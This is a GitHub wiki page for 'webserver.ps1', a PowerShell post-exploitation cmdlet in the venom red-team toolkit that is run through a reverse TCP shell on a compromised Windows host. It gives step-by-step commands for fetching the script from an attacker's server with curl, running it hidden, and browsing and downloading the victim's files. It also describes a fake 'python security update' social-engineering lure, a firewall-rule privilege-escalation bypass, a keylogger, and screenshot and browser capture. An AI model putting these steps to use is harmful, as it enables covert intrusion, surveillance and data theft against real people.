![oki1](https://user-images.githubusercontent.com/23490060/103299743-23b7df00-49f5-11eb-8e34-798b7e2edfd9.png)<br />
![oki2](https://user-images.githubusercontent.com/23490060/103299968-b22c6080-49f5-11eb-975b-fcdd58e67252.png)<br />
![oki](https://user-images.githubusercontent.com/23490060/103298009-64adf480-49f1-11eb-85af-6ca53e79d44f.png)<br />
![oki3](https://user-images.githubusercontent.com/23490060/103300167-2a932180-49f6-11eb-8611-5e871129772c.png)<br /><br />

## :octocat: SYNOPSIS

**'Find missing software patchs for privilege escalation (windows)'.**

   Author: r00t-3xp10it (SSA RedTeam @2020)<br />
   Tested Under: Windows 10 - Build 18363<br />
   Required Dependencies: none<br />
   Optional Dependencies: none<br />
   PS cmdlet Dev version: v1.3<br /><br />

## :octocat: Wiki Jump Links
**[1] - [The Reason Why](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-the-reason-why)**<br />
**[2] - [Cmdlet Description](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-cmdlet-description)**<br />
**[3] - [Cmdlet Parameters](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-cmdlet-parameters)**<br />
**[4] - [Remarks|Final Notes](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-remarksfinal-notes)**<br />
**[5] - [Download Cmdlet](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-download-cmdlet)**<br />
**[6] - [Get-Help Cmdlet](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-download-cmdlet)**<br />
**[7] - [Report Issues](https://github.com/r00t-3xp10it/venom/issues)**<br /><br />

---

<br /><br />

## :octocat: The Reason Why

   [venom](https://github.com/r00t-3xp10it/venom) amsi evasion agents are reverse tcp shell's written in diferent languages ( **PS | Python | C-exe** ).<br />
   Thats means attacker gets back a **'cmd prompt'** to interact with remote system. A fews days ago in a github<br />
   conversation **`@europol`** have ask me how to download files from compromissed machine using shell access ?<br />
   '*Because many of the native tools installed required some type of authentication or administrator privileges*' ..<br /><br />
   **My response:** Use python http.server (userland) on target machine to build an webserver, and then access it on<br />
   attacker web browser to be abble to read/download/browse directorys. **<= REMARK:** http.server its limited to<br />
   what he can do derivated to remote dir **[`ACL permissions`](https://docs.microsoft.com/en-us/windows/win32/secauthz/access-control-lists)** (R)(W)(F) attributes. (depending of **shell** privileges)<br /><br />
   **His response:** *And if target machine does not have python (http.server) installed ??*<br /><br />
   **My response:** Use [Social Engineering](https://www.webroot.com/us/en/resources/tips-articles/what-is-social-engineering) technic to trick target user into installing python..<br />

![hui](https://user-images.githubusercontent.com/23490060/98138211-c56df480-1eba-11eb-886b-4e068f9ed857.png)<br />

**Final Notes:** **[`webserver.ps1`](https://github.com/r00t-3xp10it/venom/blob/master/aux/webserver.ps1)** **IF** executed through **`powershell -WindowStyle Hidden`** parameter then it will execute in an hidden terminal, and the only thing target user see's its the MsgBox Alerting for one python security update available (pending) and the python windows installer spawning from time to time ([<**-SForce**>][<**-STime**>] configurated loops). **IF** target system has python installed then webserver only executes the server silent without any interaction with target or any terminal popup's 

If executed with administrator privileges then this cmdlet **add's one firewall rule to allow server silent connections**<br />IF the shell does not have admin privileges, then 'ComputerDefaults.exe' **EOP** will be used to create the firewall rule<br />If you wish to manual delete the firewall rule: `netsh advfirewall firewall delete rule name="python.exe"` (admin)

![add](https://user-images.githubusercontent.com/23490060/99463832-8a45d980-292e-11eb-8c82-53d65d06197c.png)

**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-synopsis)**<br />

<br /><br />

## :octocat: Cmdlet Description

   This cmdlet has written to assist [venom](https://github.com/r00t-3xp10it/venom) amsi evasion reverse tcp shell's (agents) with the ability to download files from target machine. It uses social engineering to trick target user into install Python-3.9.0.exe as a python security update (if the target user does not have python installed). This cmdlet uses curl|Start-BitsTransfer native binary [(LolBins)](https://lolbas-project.github.io/#) to download the python windows installer from www.python.org - The follow 4 steps describes how to use [webserver.ps1](https://github.com/r00t-3xp10it/venom/blob/master/aux/webserver.ps1) on venom reverse tcp shell's<br />

   1º - Place this cmdlet in attacker machine [apache2](https://httpd.apache.org/) webroot (bash prompt)<br />

        cp venom/aux/webserver.ps1 /var/www/html/webserver.ps1

   2º - Then upload the webserver using the reverse tcp shell prompt<br />

        cmd /c curl http://LHOST/webserver.ps1 -o %tmp%\webserver.ps1

   3º - Now remote execute webserver using the reverse tcp shell prompt<br />

        powershell -W 1 -File "$Env:TMP\webserver.ps1" -SForce 3 -SEnum Verbose

   4º - In attacker PC access **`'http://RHOST:8086/'`** (web browser) to read/browse/download files.<br />

![ijk](https://user-images.githubusercontent.com/23490060/98397228-ef5c1e00-2056-11eb-80b8-440fea0f8660.png)<br /><br />

** *Advantages Of using this script insted of executing: `python -m http.server LHOST LPORT` on reverse shell prompt* **<br />
**1º** - This cmdlet uses **Social Engineering** technic to trick target user into installing python http.server (IF needed).<br />
     And has written to be one venom amsi evasion (handler) auxiliary with the obvious advantages (hidden execution)<br />
     And an abundance of post-exploitation functions available such as keyloggers, capture desktop screenshots, etc...<br />

**2º** - This script executes the python process (python -m http.server) **detach (background)** from the parent process<br />
     Contrary to execute the command directly from the reverse tcp shell prompt that the only way to kill the server process<br />
     its to press **`CTRL+C`** directly from the reverse tcp shell prompt. <= This action will not only stops the server (python)<br />
     but it also stops our reverse tcp connection. Using webserver.ps1 script prevents this behavior because it runs the server<br />
     (python orphan process) and the @webserver.ps1 (powershell parent process) on diferent process thread's (detach).<br /><br />

**3º** - This cmdlet also allow users to capture **screenshots** of **MouseClicks** using the [<-SPsr>] parameter, with the<br />
     help of psr.exe native windows 10 (error report service) LolBin. **Enumerates brower** information using [<-SEnum>]<br />
     And **Bypass remote firewall 'incoming connection' msg warnings** (administrator or UserLand privileges on shell).<br /><br />

**4º** - This cmdlet allows server **multiple sessions** on diferent ports/directorys allowing us to have many server's working<br />
![multi3](https://user-images.githubusercontent.com/23490060/99862429-a2696300-2b91-11eb-83b2-9c6169b6d159.png)

**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-synopsis)**<br />

<br /><br />

## :octocat: Cmdlet Parameters

|parameter|description|type|default value|
|---|---|---|---|
|-SPath|webserver working directory absoluct path (remote)|string|"$Env:userprofile"|
|-SPort|webserver http port to use (recomended from 8080 to 8999)|int|8086|
|-SBind|webserver ip address to bind (localhost or Ip Address)|string|$null|
|-SForce|execute the python windows installer **'xx'** number of times (loop) and check<br />after each execution for python success installation to exit the loop function.<br />**OR** exit loop IF the nº of attemps set by [<**-SForce**>] Parameter is reached|int|0|
|-STime|execute the python windows installer with **'xx'** delay time in between loops<br />The delay time its set in seconds and adds extra 4 seconds to the total time.<br />**eg:** -STime **26** (**26**+4=30) == Delay of 30 sec between each [<**-SForce**>] loop|int|26|<br />
|-SRec|Capture remote desktop screenshots before continue webserver execution.<br />The screenshots will be saved on **`$Env:TMP`** remote folder for later review.<br />**Capture 5 remote desktop screenshots:** .\webserver.ps1 -SRec 5|int|0|
|-SRDelay|Capture remote desktop screenshots with **'xx'** seconds of delay between<br />each capture taken (screenshot capture loop function)|int|2|
|-SPsr|Capture **`Screenshots of MouseClicks`** for **'xx'** seconds<br />**Remark:** 'The minimum accepted capture time its 8 seconds'.<br />**Capture userclicks + screenshots for 8 seconds:** .\webserver.ps1 -SPsr 8|int|0|
|-SEnum|Remote Host Web Browser Enumeration<br />DHCP, User-Agent, Default Browser, TCP Headers, TCP connection<br />Active Tab Title, default browser install path, browser version, etc.<br />**Enumerate Browser settings:** .\webserver.ps1 -SEnum True<br /> **Agressive (verbose) enumeration** .\webserver.ps1 -SEnum Verbose|string|False|
|-Sessions|Enumerate/Kill active @webserver sessions<br />This parameter can not be used together with other parameters<br />**Enumerate active sessions:** .\webserver.ps1 -Sessions List<br />**Stop session by is PID identifier:** .\webserver.ps1 -Sessions 1234|string|False|
|-SKill  |Kill python (@webserver) remote proccess(s) in **'xx'** seconds<br />This parameter can not be used together with other parameters<br />**Kill the webserver in 2 seconds:** .\webserver.ps1 -SKill 2|int|0|
|-Download|Downloads File from attacker apache2 webroot to @webserver remote<br />working directory (Remark: 'Double quotes are mandatory in value inputs')<br />This parameter can not be used together with other parameters<br />**Syntax:** .\webserver.ps1 -Download "\<apache2-IP\>,\<FileName.ps1\>"<br />**Download File:** .\webserver.ps1 -Download "192.168.1.73,Client.ps1"|string|False|
|-Keylogger|Capture remote host keystrokes ($Env:TMP\void.exe\|void.log)<br />**Capture remote host keystrokes:** .\webserver.ps1 -Keylogger Start<br />**Stop keylogger process and delete files:** .\webserver.ps1 -Keylogger Stop|string|False|
|-EOP|Find missing software patchs for privilege escalation<br />This parameter can not be used together with other parameters<br />**Find missing KB patchs:** .\webserver.ps1 -EOP HOTFIXS<br />**Find missing software patchs:** .\webserver.ps1 -EOP CVE<br/>**Find Missing software Patchs and list KB:** .\webserver.ps1 -EOP ALL|string|False|

![rasta-mouse-EOP](https://user-images.githubusercontent.com/23490060/102644892-7f62ac80-4159-11eb-8ad2-83eb7a3318af.png)<br />

<br />

**Some syntax examples.**

    powershell -W 1 -File "$Env:TMP\webserver.ps1"
    powershell -W 1 -File "$Env:TMP\webserver.ps1" -SPsr 25 -SBind 127.0.0.1 -SPort 8090
    powershell -W 1 -File "$Env:TMP\webserver.ps1" -SForce 3 -STime 6 -SRec 3 -SEnum True
    powershell -W 1 -File "$Env:TMP\webserver.ps1" -SPort 8111 -SPath "$Env:USERPROFILE\Desktop"
    powershell -W 1 -File "$Env:TMP\webserver.ps1" -Download "192.168.1.73,Client.ps1"
    powershell -W 1 -File "$Env:TMP\webserver.ps1" -Sessions List
    powershell -W 1 -File "$Env:TMP\webserver.ps1" -SKill 2

<br /><br />

## :octocat: Remarks|Final Notes

- [x] A List of cmdline commands (**to execute in reverse tcp shell(s)**) can be found **[`here`](https://github.com/r00t-3xp10it/venom/wiki/CmdLine-&-Scripts-for-reverse-TCP-shell-addicts)**<br />
- [x] IN [<-**SPath**>] parameter declarations its **recomended** the use of double "..." quotes.
- [x] webserver.ps1 does not require admin privileges to work. **(But its limited by [`ACL permissions`](https://docs.microsoft.com/en-us/windows/win32/secauthz/access-control-lists) (R)(W))**<br />
- [x] IF not set any ip address to bind [<**-SBind**>] Then webserver.ps1 **auto-binds** the target host ip address.
- [x] All webserver.ps1 parameters are **[`NOT possitional`](https://devblogs.microsoft.com/scripting/the-problem-with-powershell-positional-parameters/)** It means that we can exec then in any order that we desire ..
- [x] The loop function stops **`=>`** IF 'python installation its found'. OR **`=>`** IF the nº of attemps 'set by [<**-SForce**>] is reached'
- [x] In reverse tcp shell (handler) exec the webserver using: `eg. powershell -W 1 -File "$env:TMP\webserver.ps1"` OR else **`.\webserver.ps1 [<-parameter>]`** command will **NOT** present any ouputs on reverse tcp shell handler.

![revtcp](https://user-images.githubusercontent.com/23490060/98631416-4b53ca80-2315-11eb-9db4-1182d37e3778.png)<br />
![keyloggerVoid](https://user-images.githubusercontent.com/23490060/101988009-137ed080-3c8f-11eb-96da-97a7574d9ecd.png)

**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-synopsis)**<br />

<br /><br />

## :octocat: Download Cmdlet

Wget Download|[Manual download](https://github.com/r00t-3xp10it/venom/blob/master/aux/webserver.ps1)

    wget https://raw.githubusercontent.com/r00t-3xp10it/venom/master/aux/webserver.ps1

## :octocat: Get-Help Cmdlet

    Get-Help .\webserver.ps1 -full

**URL:** [CmdLine & Scripts for reverse TCP shell addicts](https://github.com/r00t-3xp10it/venom/wiki/CmdLine-&-Scripts-for-reverse-TCP-shell-addicts)

<br />

**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine#octocat-synopsis)**<br />

<br />

## :octocat: SSA RedTeam @2020
